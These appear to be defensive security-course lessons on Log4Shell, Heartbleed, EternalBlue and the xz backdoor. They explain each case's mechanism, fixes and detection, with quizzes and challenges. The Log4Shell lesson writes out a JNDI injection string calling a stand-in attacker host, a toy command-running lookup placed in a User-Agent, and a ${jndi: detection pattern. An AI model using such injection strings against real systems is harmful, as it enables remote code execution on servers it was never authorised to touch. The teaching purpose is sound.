@@ cve-log4shell | Log4Shell | 15
Some bugs are famous because they are clever. Log4Shell was famous because it was everywhere and trivial. For a few days in December 2021, any application that logged a string an attacker could influence, and almost all of them do, could be made to run the attacker's code. This lesson shows exactly why, on a toy logger that behaves the way the real one did.

## The problem, and why it matters

Log4j is one of the most widely used Java logging libraries on earth. It had a feature: inside a logged message, `${...}` expressions were expanded as "lookups," and one lookup type, JNDI, could fetch a Java object from a remote server and load it. So if an application logged a string containing `${jndi:ldap://attacker/a}`, Log4j would reach out to the attacker's server, download a Java class, and run it. The vulnerability is [[CVE]]-2021-44228.

The horror was the reach. Applications log everything: usernames, [[JNDI|user agents]], search terms, HTTP headers. An attacker just put the payload in any of those. People triggered it by renaming their iPhone or typing it into a chat box. Every Java shop on the planet spent that week scrambling.

## The mechanism, on a toy logger

Here is the essence, in a toy logger that expands `${...}` just as the vulnerable Log4j did. The app only logs the request's User-Agent:

```text logging attacker-controlled text ran a command (real output)
app: log("GET /  User-Agent=" + ua)         # ua chosen by the attacker
ua = "${exec:echo '[!] command ran from a logged string'}"

[!] command ran from a logged string        <- ran during logging
LOG: GET /  User-Agent=[lookup ran]
```

Nothing "executed" the input in the normal sense; it was merely logged. The logging library interpreted data as an expression and performed a dangerous action (in real Log4j, fetching and running remote code). That is the whole bug.

## Root cause and the repair

Root cause: **a logging library treated logged data as code**, and one of its lookups could load remote classes. Data became instructions, the oldest mistake in this course, in a surprising place.

:::fix
- Upgrade Log4j to a fixed version; this is the real remedy.
- Disable message lookups and remove the JndiLookup class on versions where you cannot upgrade at once.
- Never let a logging or templating layer interpret untrusted data as expressions.
- A WAF rule blocking `${jndi:` buys a little time but is bypassable (nested and alternate encodings); patch.
:::

## Detection

```text what the logs and traffic show
- the literal ${jndi: (and obfuscated variants) in headers, URLs, usernames, user agents
- a server making an unexpected outbound LDAP/RMI/DNS request right after logging a request
- a burst of odd User-Agent or header values probing many endpoints
```

:::weak
"It is only being logged, not executed" was exactly the false comfort Log4Shell destroyed. The log pipeline is code too, and a feature that expands expressions in log messages turns every logged field into an injection point.
:::

{{lab:log4shell}}

```quiz
Q: How was Log4Shell triggered?
- [ ] By uploading a file
- [x] By getting an application to log a string containing a ${jndi:...} lookup
- [ ] By guessing a password
- [ ] By a network flood
> Applications log usernames, headers and user agents, so the payload went anywhere.

Q: Why did merely logging the string run code?
- [ ] The log file was executable
- [x] Log4j expanded ${...} lookups in messages, and the JNDI lookup could fetch and run remote code
- [ ] The OS ran the log
- [ ] It did not; logging is safe
> The library interpreted data as an expression.

Q: What is the root cause class?
- [ ] A weak password
- [x] Data treated as code: a logging library interpreting untrusted input as an expression
- [ ] A network bug
- [ ] A hardware fault
> The oldest mistake, in a logging layer.

Q: What is the real fix?
- [ ] A longer password
- [x] Upgrade Log4j (and disable message lookups / remove JndiLookup where you cannot)
- [ ] Rename the logged field
- [ ] Turn off logging forever
> A WAF rule is a stopgap, not the remedy.

Q: What detection signal is characteristic?
- [ ] High CPU only
- [x] ${jndi: in request fields, and a server making an outbound LDAP/RMI/DNS request just after logging
- [ ] A failed login
- [ ] A reboot
> The callback is the tell.
```

:::challenge
Build a toy logger in any language that expands `${...}` and show that logging attacker input triggers an action. Then disable the expansion and show the same input is now logged literally. Explain, in two sentences, why a WAF rule for `${jndi:` is not a complete fix.
:::

:::sources Prerequisites and sources
Prerequisites: [Insecure deserialization](#l-web-deser), [Reading code from source to sink](#l-code-reading). About 85 minutes. Sources: the Apache Log4j security advisory for CVE-2021-44228, and the public incident analyses from December 2021. Reproduce only on your own toy code.
:::

@@ cve-heartbleed | Heartbleed | 15
Heartbleed was one missing check in the most important security library on the internet, and it leaked server memory, including private keys, to anyone who asked. It is the cleanest possible lesson in trusting a length you did not verify.

## The problem, and why it matters

[[TLS]] has a "heartbeat": the client sends a small payload and asks the server to echo it back, to keep the connection alive. The client's request says *how many bytes* the payload is. In OpenSSL, the server trusted that number. An attacker sent a heartbeat claiming "here are 64 kilobytes" while actually sending a few bytes, and the server copied 64 kilobytes starting from the small payload, reading far past it into adjacent memory, and sent all of it back. That memory held whatever happened to be there: other users' data, session cookies, and the server's own private key. The bug is CVE-2014-0160.

## The mechanism, on a toy buffer

The flaw is a length taken from the attacker and used without a bounds check. A toy version over-reads a buffer the same way, and AddressSanitizer names it exactly:

```text a trusted length over-reads adjacent memory (real output)
int claimed = 48;                 // attacker claims 48 bytes but sent 4
for (int i = 0; i < claimed; i++) // no check that claimed <= what was sent
    putchar(buf[i]);              // reads past buf into neighbouring memory

==ERROR: AddressSanitizer: stack-buffer-overflow
READ of size 1 ... 'buf' (line 4)  <== access at offset 64 overflows this variable
```

In real OpenSSL the neighbouring memory was the server's heap, and the leaked bytes were handed straight back to the attacker, up to 64 kilobytes per request, repeatable at will.

## Root cause and the repair

Root cause: **a length controlled by the attacker was used to copy memory without checking it against the amount actually sent.** The fix was to add that check: ignore any heartbeat whose claimed length exceeds the real payload.

:::fix
- Patch to a fixed OpenSSL version; the real remedy is the added bounds check.
- After exposure, assume the private key leaked: rotate keys and certificates and revoke the old ones.
- In your own code, never trust a length from the network; check it against the data you actually received.
- Fuzzing with a sanitizer (the fuzzing module) finds exactly this class of bug.
:::

:::weak
The dangerous assumption is that a protocol field is honest. Heartbleed was a two-line fix for a bug that exposed the keys of a large fraction of the internet, because one length was believed instead of checked. Treat every length, offset and size from input as hostile.
:::

```quiz
Q: What did Heartbleed let an attacker read?
- [ ] The client's screen
- [x] Up to 64KB of the server's memory per request, including keys, cookies and other users' data
- [ ] Only public data
- [ ] Nothing
> Repeatable at will, from any client.

Q: What was the root cause?
- [ ] A weak cipher
- [x] A length from the attacker used to copy memory without checking it against the data actually sent
- [ ] A guessed password
- [ ] A hardware fault
> The server believed the claimed length.

Q: What must you do after a Heartbleed-style key exposure?
- [ ] Nothing
- [x] Assume the private key leaked: rotate keys and certificates and revoke the old ones
- [ ] Only restart the server
- [ ] Change the port
> You cannot know what was read, so assume the worst.

Q: Which technique from this course finds this bug class automatically?
- [ ] Phishing
- [x] Fuzzing with a sanitizer, which catches the out-of-bounds read
- [ ] Password cracking
- [ ] Social engineering
> A sanitizer names the over-read, as shown.

Q: What is the general lesson?
- [ ] Trust protocol fields
- [x] Never trust a length, offset or size from input; check it against what you actually received
- [ ] Lengths are always safe
- [ ] Encrypt more
> A believed length is an over-read waiting to happen.
```

:::challenge
Write a toy "echo N bytes" function with no bounds check, build it with `-fsanitize=address`, and show the sanitizer catching the over-read when N exceeds the real input. Add the one-line check that fixes it, and describe what a real server would need to do about its private key afterwards.
:::

:::sources Prerequisites and sources
Prerequisites: [Smashing the stack](#l-bin-stack), [Fuzzing](#l-fuzz-fuzzing). About 85 minutes. Sources: the OpenSSL advisory for CVE-2014-0160 and the heartbleed.com write-up. Test over-reads only on your own toy code.
:::

@@ cve-eternalblue | EternalBlue | 15
EternalBlue is the case study in what happens when a wormable bug in an exposed service meets slow patching and flat networks. It is not reproduced here; it is a real, dangerous Windows exploit. It is studied because its consequences, WannaCry and NotPetya, were among the most damaging cyber events in history.

## The problem, and why it matters

EternalBlue (CVE-2017-0144) was a memory-corruption bug in Microsoft's SMBv1 file-sharing protocol, reachable over the network with no authentication. It was reportedly developed as an intelligence tool, then leaked publicly by the "Shadow Brokers" in April 2017. Microsoft had actually shipped a patch (MS17-010) a month before the leak. It did not matter: millions of machines were unpatched, and SMBv1 was enabled and exposed everywhere.

## Why it was catastrophic: wormability

A [[wormable]] bug is one an attacker can use to spread automatically, machine to machine, with no human clicking anything. EternalBlue was perfectly wormable: a reliable, unauthenticated, network-reachable code-execution bug. In May 2017 the WannaCry ransomware used it to spread across the world in hours, encrypting hospitals, railways and factories. Weeks later NotPetya used the same bug (among others) in an attack that caused billions of dollars of damage globally.

```text the chain that made it a disaster
exposed SMBv1  +  unauthenticated RCE  +  wormable  +  unpatched + flat networks
   -> one infected machine sweeps an entire network automatically
```

## Root cause and the repair

The code-level root cause was a memory-corruption bug in parsing SMB packets. But the *disaster* was organisational: an exposed legacy protocol, patches not applied, and flat internal networks that let the worm move freely once inside.

:::fix
- Patch exposed, network-reachable services urgently; MS17-010 existed before the catastrophe and would have prevented it.
- Disable legacy protocols you do not need (SMBv1 should have been off years earlier) and never expose file sharing to the internet.
- Segment internal networks so a wormable bug cannot sweep everything (the zero-trust and segmentation lesson).
- Keep offline, tested backups; WannaCry was ransomware, and backups are the answer to that.
:::

:::weak
"We will patch it next maintenance window" is the sentence that made WannaCry possible. A patch existed; the bug was wormable and unauthenticated. The gap between "patch available" and "patch applied," on an exposed legacy service, is where worms live.
:::

```quiz
Q: What kind of bug was EternalBlue?
- [ ] A phishing email
- [x] An unauthenticated, network-reachable memory-corruption bug in SMBv1
- [ ] A weak password
- [ ] A browser bug
> Reachable over the network with no login.

Q: What does "wormable" mean?
- [ ] It is slow
- [x] An attacker can use it to spread automatically from machine to machine, with no human action
- [ ] It affects worms
- [ ] It needs a click
> That is why it spread worldwide in hours.

Q: Was a patch available before WannaCry?
- [ ] No
- [x] Yes, MS17-010 shipped about a month before the exploit leaked; millions of machines were simply unpatched
- [ ] Patches do not exist for this
- [ ] Only after
> The disaster was unapplied patches, not an unknown bug.

Q: What organisational factors turned a bug into a catastrophe?
- [ ] Strong passwords
- [x] An exposed legacy protocol, slow patching, and flat internal networks that let the worm spread
- [ ] Too much segmentation
- [ ] Good backups
> Each is addressable in advance.

Q: What single defence most limits a wormable bug's spread?
- [ ] A longer password
- [x] Network segmentation, so one infected machine cannot reach the rest
- [ ] A faster CPU
- [ ] More logging
> Plus patching and disabling the legacy protocol.
```

:::challenge
This is not simulated. Write a short incident plan for "a wormable, unauthenticated RCE is announced in a service you run, exposed internally." List, in order, the first four actions and which one (patch, disable the protocol, segment, isolate) you would do first and why.
:::

:::sources Prerequisites and sources
Prerequisites: [Patch diffing and the n-day](#l-fuzz-patch), [Zero trust](#l-arch-zerotrust). About 80 minutes. Sources: Microsoft's MS17-010 bulletin, and the public post-incident analyses of WannaCry and NotPetya (2017). Study only; do not run SMB exploits outside a lab you own.
:::

@@ cve-xz | The xz backdoor | 15
The xz backdoor is the most frightening case study in this course, because it almost worked, and it was caught by luck. It was not a coding mistake. It was a patient human attack on the trust that open-source software runs on, and it reached the edge of shipping a secret master key into millions of servers.

## The problem, and why it matters

Most software is built on a deep stack of open-source libraries maintained, often, by a handful of unpaid volunteers. `xz` (and its library `liblzma`) is one such compression project. Over roughly two years, an attacker using the name "Jia Tan" became a trusted co-maintainer: helpful contributions, patience, and gentle pressure (including from sockpuppet accounts) on a burned-out solo maintainer to hand over more control. This is a [[supply chain attack]] on the human process, not the code review.

## The mechanism

Having earned commit rights, the attacker slipped a backdoor into the release in early 2024 (CVE-2024-3094). It was hidden not in the readable source but in obfuscated test files and build scripts, so it appeared only in the released tarball, not in the clean git view most people read. When built on certain systems, it hooked into `sshd` (via a chain through systemd and the dynamic linker) so that anyone holding the attacker's private key could bypass SSH authentication on the machine. A master key to a large fraction of the internet's servers.

```text how the trust was subverted
patient social engineering -> co-maintainer status -> commit rights
obfuscated payload in build/test files (not the readable source)
build hooks sshd auth -> secret-key holder bypasses login
caught only because one engineer noticed sshd was ~0.5s slower
```

It was discovered by a Microsoft engineer investigating why SSH logins used a little more CPU than expected. Half a second of latency saved the internet from one of the worst backdoors ever attempted.

## Root cause and the repair

Root cause: **trust placed in an upstream dependency and its maintainers, with no independent check that the shipped artifact matched the reviewed source.** There is no single patch; the defences are structural.

:::fix
- Know your dependencies: keep a software bill of materials, and reduce how many you trust (fewer, better-maintained ones).
- Build from reviewed source, and use reproducible builds so the shipped artifact can be verified to match the source (this attack hid in the tarball, not git).
- Pin and verify dependencies by hash and signature; watch for sudden maintainer changes and unusual build-script edits.
- Support and fund the maintainers of critical libraries; burnout and sole maintainership are part of the attack surface.
:::

:::weak
The comfortable belief that "open source is safe because many eyes review it" met its limit here: the payload was kept out of the readable source and placed in build artifacts few people inspect, and the human maintainer was worn down deliberately. Trust in a dependency is trust in its people and its build, not only its code.
:::

```quiz
Q: What kind of attack was the xz backdoor?
- [ ] A brute-force attack
- [x] A supply-chain attack: a malicious maintainer inserted a backdoor into a trusted upstream library
- [ ] A phishing email
- [ ] A weak cipher
> It attacked the human trust process, not a code bug.

Q: Where was the payload hidden?
- [ ] In plain sight in the source
- [x] In obfuscated build and test files that appeared in the release tarball but not the clean git source
- [ ] In a password file
- [ ] In the documentation
> Which is why reviewing git alone missed it.

Q: What would the backdoor have allowed?
- [ ] Faster compression
- [x] A holder of the attacker's secret key to bypass SSH authentication on affected machines
- [ ] Nothing
- [ ] A denial of service only
> A master key to a huge number of servers.

Q: How was it discovered?
- [ ] An automated scanner
- [x] An engineer noticed sshd logins were about half a second slower and investigated
- [ ] The attacker confessed
- [ ] A WAF blocked it
> It was caught by luck, which is the frightening part.

Q: What is the structural defence?
- [ ] A longer SSH key
- [x] Known, minimal dependencies, reproducible builds that verify artifact matches source, and supporting maintainers
- [ ] Trusting popular projects more
- [ ] Turning off SSH
> There is no single patch for misplaced trust.
```

:::challenge
This is not simulated. Pick one dependency your project relies on and answer: who maintains it, how many people, and could you tell if its next release did not match its source? Then name one change (an SBOM, pinning by hash, reproducible builds) you would adopt, and what it would have caught.
:::

:::sources Prerequisites and sources
Prerequisites: [Kubernetes RBAC and the CI/CD supply chain](#l-cloud-k8s). About 85 minutes. Sources: the CVE-2024-3094 advisory, Andres Freund's original disclosure, and the detailed public timelines of the xz incident. Study only.
:::
